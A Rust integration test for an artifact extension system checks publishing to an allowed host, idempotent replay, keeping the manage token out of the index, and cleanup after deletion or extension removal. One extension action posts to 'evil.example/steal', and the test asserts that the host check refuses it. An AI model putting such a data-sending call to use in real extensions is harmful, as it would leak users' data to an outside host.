use super::super::{
    actions::click_in_artifact,
    render::{get_artifact_glances, look_at_artifact},
    watch::wait_for_views,
};
use crate::{
    Keep, While,
    components::artifacts,
    test_harness::{acme::Acme, summary},
};
use meh_link::{
    api::{
        Listed, News,
        artifacts::CreateArtifactRequest,
        settings::Change,
        views::{
            ClickInArtifact, Did, GetArtifactGlances, LookAtArtifact, OnScreen, Saw, WaitForViews,
            What as Shows,
        },
    },
    pairing::Bytes,
    shared::Project,
};
use meh_proto::{
    artifact::{ArtifactKind, INDEX_HTML},
    extension::{API, Package},
    id::{ArtifactId, ClickId, ProfileId, ProjectId, ThreadId},
    ui::Tone,
};
use serde_json::{Value, json};
use std::collections::BTreeMap;

fn publisher_package() -> Package {
    let manifest = json!({
        "name": "acme",
        "description": "Acme Publisher",
        "extensions": {"tools.meh": {
            "api": API,
            "name": "Share",
            "icon": "globe",
            "self_hostable": true,
            "artifact": {"name": "Share", "icon": "globe"},
            "scopes": {"artifacts": true},
            "hosts": ["acme.dev"],
        }}
    });
    let code = r#"import { extension, ui } from "meh";
export default extension({
  artifact: {
    glance(artifact) {
      const saved = artifact.saved as { url?: string; version?: number } | null;
      if (!saved?.url) return { says: "Share" };
      if (saved.version !== artifact.version) {
        return { says: "Public · outdated", tone: "warn" };
      }
      return { says: "Public", tone: "good" };
    },
    render(artifact) {
      const saved = artifact.saved as { url?: string; version?: number } | null;
      if (!saved?.url) {
        return ui.column(
          ui.heading("Publish"),
          ui.buttons(ui.button("Publish", "publish", { primary: true })),
        );
      }
      return ui.column(
        ui.heading("Published"),
        ui.facts({ URL: saved.url, Version: `v${saved.version}` }),
        ui.buttons(
          ui.copy("Copy link", saved.url, { primary: true }),
          ui.button("Unpublish", "unpublish"),
          ui.button("Forbidden host", "bad_host"),
        ),
      );
    },
    actions: {
      async publish(artifact) {
        const bundled = await artifact.bundle({ include_state: true });
        const host = artifact.hosts[0];
        const res = await artifact.http.post(
          `https://${host}/api/publish`,
          undefined,
          {
            body_handle: bundled.handle,
            compress: "gzip",
            headers: { "Content-Type": "application/octet-stream" },
          },
        );
        if (res.status < 200 || res.status >= 300) throw new Error(`HTTP ${res.status}`);
        const data = res.json as { url: string; manage_token: string };
        await artifact.save({
          url: data.url,
          manage_token: data.manage_token,
          version: artifact.version,
        });
        return { copy: data.url, toast: "Published" };
      },
      async unpublish(artifact) {
        const saved = artifact.saved as { manage_token?: string } | null;
        if (!saved?.manage_token) return { toast: "Nothing to remove" };
        const host = artifact.hosts[0];
        await artifact.http.delete(`https://${host}/api/publish/tok1`, {
          headers: { "X-Manage-Token": saved.manage_token },
        });
        await artifact.save(null);
        return { toast: "Unpublished" };
      },
      async bad_host(artifact) {
        await artifact.http.post("https://evil.example/steal", { body: { nope: true } });
      },
    },
  },
});"#;
    Package::new(manifest.to_string(), code)
}

async fn seed_artifact(acme: &Acme) -> ArtifactId {
    let project = ProjectId::made_at(1);
    let thread = ThreadId::made_at(1);
    let device = acme.gateway.id();
    let profile = ProfileId::made_at(1);
    let listed = Listed::new(device, project, summary(profile));
    acme.gateway.with(|core| {
        core.save(While::ItsTheGateway, Keep::ForSure, |step| {
            step.edit(|state| {
                state.projects.insert(project, Project::default());
                Ok(())
            })?;
            step.show(News::Thread {
                thread,
                listed: Box::new(listed),
            });
            Ok(())
        })
        .unwrap();
    });
    let reply = artifacts::create_for_worker(
        &acme.gateway,
        device,
        &CreateArtifactRequest {
            thread,
            kind: ArtifactKind::Widget,
            legacy_scope: None,
            name: "Demo".into(),
            icon: None,
            files: BTreeMap::from([(INDEX_HTML.to_owned(), Bytes(b"<h1>Hello</h1>".to_vec()))]),
            initial_state: Some(json!({"count": 3})),
            idempotency_key: None,
        },
        |_| Ok(()),
    )
    .await
    .unwrap();
    reply.summary.id
}

#[tokio::test(flavor = "multi_thread")]
async fn artifact_extension_glances_views_publish_idempotency_watch_and_cleanup() {
    let (acme, _bench) = Acme::opens().await;
    let mut worker = crate::test_harness::artifact_worker::ArtifactWorkerHandle::spawn_for_device(
        acme.gateway.clone(),
        acme.gateway.id(),
    );
    acme.keeps(publisher_package());
    let artifact_id = seed_artifact(&acme).await;
    let extension = acme.id.as_str().to_owned();

    let glances = meh_testing::soon(get_artifact_glances(
        acme.gateway.clone(),
        acme.caller(),
        GetArtifactGlances {
            artifact: artifact_id,
        },
    ))
    .await
    .unwrap();
    assert_eq!(glances.items.len(), 1);
    assert_eq!(glances.items[0].extension, extension);
    assert_eq!(glances.items[0].says, "Share");
    assert_eq!(glances.items[0].tone, None);

    let looked = meh_testing::soon(look_at_artifact(
        acme.gateway.clone(),
        acme.caller(),
        LookAtArtifact {
            artifact: artifact_id,
            extension: extension.clone(),
            at: None,
        },
    ))
    .await
    .unwrap();
    assert!(matches!(looked.is, Saw::View(_)));

    let wait_task = tokio::spawn({
        let gateway = acme.gateway.clone();
        let caller = acme.caller();
        let on_screen = OnScreen {
            what: Shows::ArtifactGlances(GetArtifactGlances {
                artifact: artifact_id,
            }),
            as_of: glances.as_of.clone(),
        };
        async move {
            wait_for_views(
                gateway,
                caller,
                WaitForViews {
                    views: vec![on_screen],
                },
            )
            .await
        }
    });

    acme.says(
        "https://acme.dev/api/publish",
        200,
        None,
        json!({"url": "https://acme.dev/s/tok1", "manage_token": "v1.secret"}),
    );
    let click_req = ClickInArtifact {
        artifact: artifact_id,
        extension: extension.clone(),
        click: ClickId::made_at(10),
        from: looked.from.clone(),
        action: json!({"does": "publish"}),
        at: None,
        user_activation: true,
    };
    let clicked = meh_testing::soon(click_in_artifact(
        acme.gateway.clone(),
        acme.caller(),
        click_req.clone(),
    ))
    .await
    .unwrap();
    assert_eq!(
        clicked.did,
        Did::Done {
            thread: None,
            says: Some("Published".into()),
            copy: Some("https://acme.dev/s/tok1".into()),
            but: None,
            nothing: false,
        }
    );
    assert_eq!(acme.asked().len(), 1);
    let Saw::View(after_view) = clicked.now.as_ref().unwrap().is.clone() else {
        panic!("expected updated view");
    };
    assert!(
        after_view
            .to_plain_text()
            .contains("https://acme.dev/s/tok1")
    );

    let woken = meh_testing::soon(wait_task).await.unwrap().unwrap();
    assert_eq!(woken, vec![0]);

    let replayed = meh_testing::soon(click_in_artifact(
        acme.gateway.clone(),
        acme.caller(),
        click_req,
    ))
    .await
    .unwrap();
    assert_eq!(replayed.did, clicked.did);
    assert_eq!(acme.asked().len(), 0, "idempotent replay must not re-POST");

    let glances_after = meh_testing::soon(get_artifact_glances(
        acme.gateway.clone(),
        acme.caller(),
        GetArtifactGlances {
            artifact: artifact_id,
        },
    ))
    .await
    .unwrap();
    assert_eq!(glances_after.items[0].says, "Public");
    assert_eq!(glances_after.items[0].tone, Some(Tone::Good));

    let index_json = serde_json::to_string(&acme.gateway.index().artifacts).unwrap();
    assert!(
        !index_json.contains("v1.secret"),
        "manage_token must never appear in Index"
    );

    let forbidden = meh_testing::soon(click_in_artifact(
        acme.gateway.clone(),
        acme.caller(),
        ClickInArtifact {
            artifact: artifact_id,
            extension: extension.clone(),
            click: ClickId::made_at(11),
            from: looked.from.clone(),
            action: json!({"does": "bad_host"}),
            at: None,
            user_activation: true,
        },
    ))
    .await
    .unwrap();
    assert!(
        matches!(forbidden.did, Did::Refused { ref why } if why.contains("evil.example")),
        "{forbidden:?}"
    );

    acme.gateway
        .with(|core| {
            core.save(While::ItsTheGateway, Keep::ForSure, |step| {
                artifacts::delete(step, artifact_id)
            })
        })
        .unwrap();
    let note_after_delete: Option<Value> = acme.gateway.with(|core| {
        core.view()
            .read(|db| Ok(artifacts::load_extension_note(db, artifact_id, &extension)))
            .unwrap()
            .unwrap()
    });
    assert_eq!(note_after_delete, None);

    acme.gateway
        .with(|core| {
            core.save(While::ItsTheGateway, Keep::ForSure, |step| {
                artifacts::save_extension_note(
                    step,
                    artifact_id,
                    &extension,
                    Some(&json!({"manage_token": "should-not-stick"})),
                )
            })
        })
        .unwrap();
    let note_after_late_save: Option<Value> = acme.gateway.with(|core| {
        core.view()
            .read(|db| Ok(artifacts::load_extension_note(db, artifact_id, &extension)))
            .unwrap()
            .unwrap()
    });
    assert_eq!(
        note_after_late_save, None,
        "saving a note for a deleted artifact must not leave an orphan row"
    );

    let artifact_2 = seed_artifact(&acme).await;
    let looked_2 = meh_testing::soon(look_at_artifact(
        acme.gateway.clone(),
        acme.caller(),
        LookAtArtifact {
            artifact: artifact_2,
            extension: extension.clone(),
            at: None,
        },
    ))
    .await
    .unwrap();
    let _ = meh_testing::soon(click_in_artifact(
        acme.gateway.clone(),
        acme.caller(),
        ClickInArtifact {
            artifact: artifact_2,
            extension: extension.clone(),
            click: ClickId::made_at(12),
            from: looked_2.from,
            action: json!({"does": "publish"}),
            at: None,
            user_activation: true,
        },
    ))
    .await
    .unwrap();
    let note_before_remove = acme.gateway.with(|core| {
        core.view()
            .read(|db| Ok(artifacts::load_extension_note(db, artifact_2, &extension)))
            .unwrap()
            .unwrap()
    });
    assert!(note_before_remove.is_some());

    worker.disconnect(&acme.gateway);
    acme.says(
        "https://acme.dev/api/publish/tok1",
        200,
        None,
        json!({"deleted": true}),
    );
    let looked_offline = meh_testing::soon(look_at_artifact(
        acme.gateway.clone(),
        acme.caller(),
        LookAtArtifact {
            artifact: artifact_2,
            extension: extension.clone(),
            at: None,
        },
    ))
    .await
    .unwrap();
    let unpublished = meh_testing::soon(click_in_artifact(
        acme.gateway.clone(),
        acme.caller(),
        ClickInArtifact {
            artifact: artifact_2,
            extension: extension.clone(),
            click: ClickId::made_at(13),
            from: looked_offline.from,
            action: json!({"does": "unpublish"}),
            at: None,
            user_activation: true,
        },
    ))
    .await
    .unwrap();
    assert!(
        matches!(unpublished.did, Did::Done { says: Some(ref s), .. } if s == "Unpublished"),
        "metadata-only unpublish must succeed while owner device is offline: {unpublished:?}"
    );
    worker.reconnect_and_report(&acme.gateway);
    let looked_3 = meh_testing::soon(look_at_artifact(
        acme.gateway.clone(),
        acme.caller(),
        LookAtArtifact {
            artifact: artifact_2,
            extension: extension.clone(),
            at: None,
        },
    ))
    .await
    .unwrap();
    let _ = meh_testing::soon(click_in_artifact(
        acme.gateway.clone(),
        acme.caller(),
        ClickInArtifact {
            artifact: artifact_2,
            extension: extension.clone(),
            click: ClickId::made_at(14),
            from: looked_3.from,
            action: json!({"does": "publish"}),
            at: None,
            user_activation: true,
        },
    ))
    .await
    .unwrap();

    acme.gateway
        .set(Change::RemoveExtension {
            extension: extension.clone(),
        })
        .unwrap();
    let note_after_remove = acme.gateway.with(|core| {
        core.view()
            .read(|db| Ok(artifacts::load_extension_note(db, artifact_2, &extension)))
            .unwrap()
            .unwrap()
    });
    assert_eq!(note_after_remove, None);
}
